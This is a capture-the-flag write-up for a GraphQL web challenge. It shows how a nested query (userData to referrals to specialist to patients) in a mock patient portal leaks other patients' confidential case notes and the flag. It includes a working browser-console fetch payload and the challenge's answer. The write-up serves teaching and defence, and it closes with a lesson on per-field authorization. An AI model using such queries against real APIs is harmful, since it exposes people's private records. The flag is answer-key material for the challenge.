# MedGraph Reloaded

**Category:** web
**Flag:** `TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}`

A patient portal ("MedGraph: Reloaded") backed by a **GraphQL** API at `/graphql`. You log in as a demo patient, but the GraphQL resolver only enforces access control at the top level — nested relationships leak everyone's data.

## The bug: broken object-level auth on nested fields

The server checks that you can see *your* `userData`, but it doesn't re-check authorization as you traverse into related objects. So you can walk `userData → referrals → specialist → patients` and read other patients' confidential case notes — including one that holds the flag.

From the browser console on the dashboard:

```js
fetch('/graphql', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    query: '{ userData { referrals { specialist { patients { id name caseNotes } } } } }'
  })
}).then(r => r.json()).then(j => console.log(JSON.stringify(j, null, 2)));
```

([`graphql.png`](graphql.png))

The response includes another patient's record:

```json
{ "caseNotes": "Confidential case note. Internal access-verification marker: TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}",
  "id": 202, "name": "Morgan Vale" }
```

```flag
TUCTF{r00t_ch3cks_d0nt_c0v3r_th3_br4nch3s}
```

## Lesson

GraphQL authorization has to be enforced per-field/per-edge. A root-level check ("can this user see their own data?") does nothing for the arbitrary graph you can reach through nested relations — exactly what the flag says.
